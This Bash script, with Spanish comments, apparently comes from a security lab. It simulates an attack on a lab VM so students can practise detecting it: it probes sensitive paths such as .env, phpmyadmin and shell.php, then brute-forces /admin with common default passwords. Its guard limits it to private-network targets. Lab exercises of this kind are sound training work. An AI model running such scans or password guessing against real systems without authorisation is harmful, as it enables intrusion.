#!/bin/bash
# Genera el incidente simulado (escaneo de rutas + fuerza bruta a /admin) CONTRA LA VM DEL LAB.
# Ejecutar desde OTRA máquina (tu Windows/Git Bash o segunda VM).
source "$(dirname "$0")/00_variables.sh"
case "$TARGET" in 192.168.*|10.*|172.16.*) ;; *) echo "Solo red de laboratorio"; exit 1;; esac
echo "[1] Escaneo de rutas (404)"
for p in admin login wp-login.php phpmyadmin .env backup.zip config.php test shell.php cgi-bin/test.cgi; do curl -sk -o /dev/null "https://$TARGET/$p"; done
for i in $(seq 1 30); do curl -sk -o /dev/null "https://$TARGET/ruta$i"; done
echo "[2] Fuerza bruta (contraseñas de prueba) contra /admin"
for pw in 1234 admin password qwerty letmein 123456 root test; do curl -sk -u admin:$pw -o /dev/null -w "$pw -> %{http_code}\n" "https://$TARGET/admin/"; done
echo "Listo. Revisar con 09_incidente.sh en la VM."
